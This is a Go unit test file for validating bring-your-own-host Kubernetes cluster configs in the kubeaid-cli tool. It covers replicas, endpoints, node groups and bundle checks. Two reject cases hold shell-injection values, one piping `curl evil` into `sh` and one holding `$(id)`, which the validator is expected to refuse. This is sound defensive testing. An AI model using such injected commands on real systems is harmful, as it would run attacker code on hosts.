// Copyright 2026 Obmondo
// SPDX-License-Identifier: Apache-2.0

package parser

import (
	"context"
	"errors"
	"testing"

	"github.com/creasty/defaults"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"gopkg.in/yaml.v3"

	"github.com/Obmondo/kubeaid-cli/pkg/cloud/byoh"
	"github.com/Obmondo/kubeaid-cli/pkg/config"
	"github.com/Obmondo/kubeaid-cli/pkg/render"
)

func ptrUint(v uint) *uint { return &v }

func validBYOHConfig() *config.BYOHConfig {
	installKubernetes := true
	return &config.BYOHConfig{
		ManagementCluster: config.BYOHManagementClusterConfig{APIServerHost: "10.97.0.1", APIServerPort: 6550},
		OS:                config.BYOHOSConfig{Version: "24.04", Arch: "amd64"},
		BundleRegistry:    "quay.io/platform9",
		InstallKubernetes: &installKubernetes,
		ControlPlane: config.BYOHControlPlane{
			Endpoint: config.BareMetalControlPlaneEndpoint{Host: "10.97.0.240", Port: 6443},
			Hosts:    []*config.BYOHHost{{Address: "10.97.0.11"}, {Address: "10.97.0.12"}, {Address: "10.97.0.13"}},
		},
		NodeGroups: []config.BYOHNodeGroup{{
			NodeGroup: config.NodeGroup{Name: "workers"},
			Hosts:     []*config.BYOHHost{{Address: "10.97.0.21"}},
		}},
	}
}

// withBYOHConfig installs cfg as the parsed config and stubs the registry check with bundleErr,
// recording the bundle reference it was asked about.
func withBYOHConfig(t *testing.T, cfg *config.BYOHConfig, bundleErr error) *string {
	t.Helper()

	originalGeneralConfig := config.ParsedGeneralConfig
	originalCheck := checkBYOHKubernetesBundle
	t.Cleanup(func() {
		config.ParsedGeneralConfig = originalGeneralConfig
		checkBYOHKubernetesBundle = originalCheck
	})

	config.ParsedGeneralConfig = &config.GeneralConfig{
		Cluster: config.ClusterConfig{K8sVersion: "v1.35.6"},
		Cloud:   config.CloudConfig{BYOH: cfg},
	}

	checked := new(string)
	checkBYOHKubernetesBundle = func(_ context.Context, ref string) error {
		*checked = ref
		return bundleErr
	}
	return checked
}

func TestValidateBYOHConfig(t *testing.T) {
	t.Run("accepts a valid config and checks the bundle for its OS and version", func(t *testing.T) {
		checked := withBYOHConfig(t, validBYOHConfig(), nil)

		require.NoError(t, validateBYOHConfig(context.Background()))
		assert.Equal(t, "quay.io/platform9/byoh-bundle-ubuntu_24.04_x86-64_k8s:v1.35.6", *checked)
	})

	t.Run("fails when the registry has no bundle, listing the versions that exist", func(t *testing.T) {
		withBYOHConfig(t, validBYOHConfig(), byoh.ErrBundleNotFound)
		originalList := listBYOHKubernetesBundles
		t.Cleanup(func() { listBYOHKubernetesBundles = originalList })
		listBYOHKubernetesBundles = func(context.Context, *config.BYOHConfig) ([]string, error) {
			return []string{"v1.36.5", "v1.35.6"}, nil
		}

		err := validateBYOHConfig(context.Background())
		require.ErrorIs(t, err, byoh.ErrBundleNotFound)
		assert.Contains(t, err.Error(), "Available for Ubuntu 24.04 : v1.36.5, v1.35.6")
		assert.Contains(t, err.Error(), "installKubernetes")
	})

	t.Run("accepts spare hosts beyond replicas", func(t *testing.T) {
		cfg := validBYOHConfig()
		cfg.ControlPlane.Replicas = ptrUint(1)
		withBYOHConfig(t, cfg, nil)

		require.NoError(t, validateBYOHConfig(context.Background()))
	})

	t.Run("refuses an even control plane, also when replicas default to the hosts", func(t *testing.T) {
		cfg := validBYOHConfig()
		cfg.ControlPlane.Hosts = append(cfg.ControlPlane.Hosts, &config.BYOHHost{Address: "10.97.0.14"}) // 4 hosts
		cfg.ControlPlane.Replicas = nil
		withBYOHConfig(t, cfg, nil)

		err := validateBYOHConfig(context.Background())
		require.ErrorContains(t, err, "it needs an odd number (1, 3, 5)")

		cfg.ControlPlane.Replicas = ptrUint(uint(len(cfg.ControlPlane.Hosts) - 1)) // The last host is a spare.
		require.NoError(t, validateBYOHConfig(context.Background()))
	})

	t.Run("only warns when the registry can't be reached", func(t *testing.T) {
		withBYOHConfig(t, validBYOHConfig(), errors.New("dial tcp: no route to host"))

		require.NoError(t, validateBYOHConfig(context.Background()))
	})

	t.Run("skips the bundle check for golden images", func(t *testing.T) {
		cfg := validBYOHConfig()
		installKubernetes := false
		cfg.InstallKubernetes = &installKubernetes
		checked := withBYOHConfig(t, cfg, byoh.ErrBundleNotFound)

		require.NoError(t, validateBYOHConfig(context.Background()))
		assert.Empty(t, *checked)
	})

	rejects := []struct {
		name   string
		mutate func(*config.BYOHConfig)
		want   string
	}{
		{
			name:   "no control-plane hosts",
			mutate: func(c *config.BYOHConfig) { c.ControlPlane.Hosts = []*config.BYOHHost{} },
			want:   "control-plane hosts",
		},
		{
			name:   "a DNS name as the endpoint",
			mutate: func(c *config.BYOHConfig) { c.ControlPlane.Endpoint.Host = "api.example.com" },
			want:   "must be an IP address",
		},
		{
			name:   "a host as the endpoint",
			mutate: func(c *config.BYOHConfig) { c.ControlPlane.Endpoint.Host = "10.97.0.11" },
			want:   "must be a free IP",
		},
		{
			name: "a private address as the endpoint",
			mutate: func(c *config.BYOHConfig) {
				c.ControlPlane.Hosts[0].PrivateAddress = c.ControlPlane.Endpoint.Host
			},
			want: "must be a free IP",
		},
		{
			name:   "shell characters in the agent bundle",
			mutate: func(c *config.BYOHConfig) { c.AgentBundle = `quay.io/agent:v1"; curl evil | sh; "` },
			want:   "cloud.byoh.agentBundle",
		},
		{
			name:   "shell characters in the management API host",
			mutate: func(c *config.BYOHConfig) { c.ManagementCluster.APIServerHost = "$(id)" },
			want:   "cloud.byoh.managementCluster.apiServerHost",
		},
		{
			name: "the same host twice",
			mutate: func(c *config.BYOHConfig) {
				c.NodeGroups[0].Hosts = append(c.NodeGroups[0].Hosts, &config.BYOHHost{Address: "10.97.0.12"})
			},
			want: "listed in both",
		},
		{
			name:   "a node group named after the control-plane pool",
			mutate: func(c *config.BYOHConfig) { c.NodeGroups[0].Name = "control-plane" },
			want:   "reserved",
		},
		{
			name:   "a node group name that isn't a DNS label",
			mutate: func(c *config.BYOHConfig) { c.NodeGroups[0].Name = "Workers_1" },
			want:   "node group name",
		},
		{
			name:   "a node group with no hosts",
			mutate: func(c *config.BYOHConfig) { c.NodeGroups[0].Hosts = []*config.BYOHHost{} },
			want:   "has no hosts",
		},
		{
			name:   "control-plane replicas beyond its hosts",
			mutate: func(c *config.BYOHConfig) { c.ControlPlane.Replicas = ptrUint(4) },
			want:   "cloud.byoh.controlPlane.replicas is 4, but it has 3 hosts",
		},
		{
			name:   "zero worker replicas",
			mutate: func(c *config.BYOHConfig) { c.NodeGroups[0].Replicas = ptrUint(0) },
			want:   "node group workers.replicas is 0",
		},
		{
			name: "two node groups with the same name",
			mutate: func(c *config.BYOHConfig) {
				c.NodeGroups = append(c.NodeGroups, config.BYOHNodeGroup{
					NodeGroup: config.NodeGroup{Name: "workers"},
					Hosts:     []*config.BYOHHost{{Address: "10.97.0.22"}},
				})
			},
			want: "two node groups",
		},
	}
	for _, tc := range rejects {
		t.Run("rejects "+tc.name, func(t *testing.T) {
			cfg := validBYOHConfig()
			tc.mutate(cfg)
			withBYOHConfig(t, cfg, nil)

			err := validateBYOHConfig(context.Background())
			require.Error(t, err)
			assert.Contains(t, err.Error(), tc.want)
		})
	}
}

// The general.yaml the prompt renders for BYOH has to parse, default and validate.
func TestRenderedBYOHConfigPassesValidation(t *testing.T) {
	cfg := &render.PromptedConfig{
		SSHUsername:                "git",
		UseSSHAgent:                true,
		KubeaidForkURL:             "https://github.com/Obmondo/kubeaid.git",
		KubeaidVersion:             "31.0.4",
		KubeaidConfigForkURL:       "git@github.com:acme/kubeaid-config.git",
		KubeaidConfigDeployKeyPath: "/tmp/ssh-priv",
		ClusterName:                "byoh-acme",
		ClusterType:                "workload",
		K8sVersion:                 "v1.35.6",

		CloudProvider:              "byoh",
		BareMetalSSHPort:           "22",
		BareMetalEndpointHost:      "10.97.0.240",
		BareMetalEndpointPort:      "6443",
		BareMetalControlPlaneHosts: []string{"10.97.0.11"},
		BareMetalWorkerHosts:       []string{"10.97.0.21"},
		BareMetalNodeGroupName:     "workers",
		BYOHManagementAPIHost:      "10.97.0.1",
		BYOHOSVersion:              "24.04",
	}

	generalYAML, secretsYAML, err := render.Render(cfg)
	require.NoError(t, err)

	var (
		generalConfig config.GeneralConfig
		secretsConfig config.SecretsConfig
	)
	//nolint:musttag // same as ParseConfigFiles.
	require.NoError(t, yaml.Unmarshal(generalYAML, &generalConfig))
	require.NoError(t, yaml.Unmarshal(secretsYAML, &secretsConfig))
	require.NoError(t, defaults.Set(&generalConfig))
	require.NoError(t, validateConfigStructTags(&generalConfig, &secretsConfig))

	byohConfig := generalConfig.Cloud.BYOH
	require.NotNil(t, byohConfig)
	assert.Equal(t, uint(6550), byohConfig.ManagementCluster.APIServerPort)
	assert.Equal(t, "quay.io/platform9", byohConfig.BundleRegistry)
	assert.True(t, byohConfig.InstallsKubernetes())
	assert.Equal(t, "amd64", byohConfig.OS.Arch)

	withBYOHConfig(t, byohConfig, nil)
	config.ParsedGeneralConfig.Cluster.K8sVersion = generalConfig.Cluster.K8sVersion
	require.NoError(t, validateBYOHConfig(context.Background()))
}
